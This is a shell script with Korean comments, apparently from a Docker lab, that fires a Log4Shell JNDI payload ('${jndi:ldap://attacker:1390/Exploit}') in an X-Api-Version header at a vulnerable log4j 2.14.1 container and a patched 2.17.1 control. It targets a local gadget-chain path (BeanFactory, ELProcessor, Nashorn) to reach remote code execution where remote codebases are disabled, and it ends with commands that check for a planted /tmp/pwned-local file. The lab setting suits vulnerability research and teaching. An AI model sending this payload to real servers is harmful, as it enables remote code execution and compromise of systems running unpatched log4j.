#!/bin/sh
# =======================================================
# Log4Shell 로컬 가젯 체인 공격 트리거
# (BeanFactory + ELProcessor via forceString)
#
# 조건 ③: trustURLCodebase=false 환경에서 로컬 클래스만으로
#          RCE를 달성하는 공격 경로
#
# 사용법: docker exec attacker /attacker/attack-gadget.sh
# =======================================================

# 로컬 가젯 체인용 페이로드 (포트 1390)
PAYLOAD_GADGET='${jndi:ldap://attacker:1390/Exploit}'

echo "============================================================"
echo " Log4Shell - Local Gadget Chain Attack"
echo " Gadget : BeanFactory + ELProcessor (Nashorn)"
echo " Target : trustURLCodebase=false (JDK 8u212+)"
echo " Payload: ${PAYLOAD_GADGET}"
echo "============================================================"

echo ""
echo "=== [1] victim-v2 (JDK 8u212 / log4j 2.14.1 / Tomcat 9.0.46) ==="
echo "    조건③: trustURLCodebase=false + 로컬 가젯 체인"
echo "    기대: BeanFactory → ELProcessor.eval() → Nashorn → RCE"
curl -s -o /dev/null -w "HTTP %{http_code}\n" \
  -H "X-Api-Version: ${PAYLOAD_GADGET}" \
  http://victim-v2:8182/

sleep 3

echo ""
echo "=== [2] victim-v3 (JDK 11 / log4j 2.17.1 / 대조군) ==="
echo "    조건④: log4j 2.17.1 → JNDI lookup 비활성화"
echo "    기대: JNDI lookup 자체가 차단됨"
curl -s -o /dev/null -w "HTTP %{http_code}\n" \
  -H "X-Api-Version: ${PAYLOAD_GADGET}" \
  http://victim-v3:8182/

sleep 3

echo ""
echo "============================================"
echo " 검증 명령어:"
echo "   docker exec victim-v2 cat /tmp/pwned-local"
echo "   docker exec victim-v3 cat /tmp/pwned-local"
echo "   docker logs attacker 2>&1 | tail -20"
echo "   cat /attacker/gadget-ldap.log"
echo "============================================"
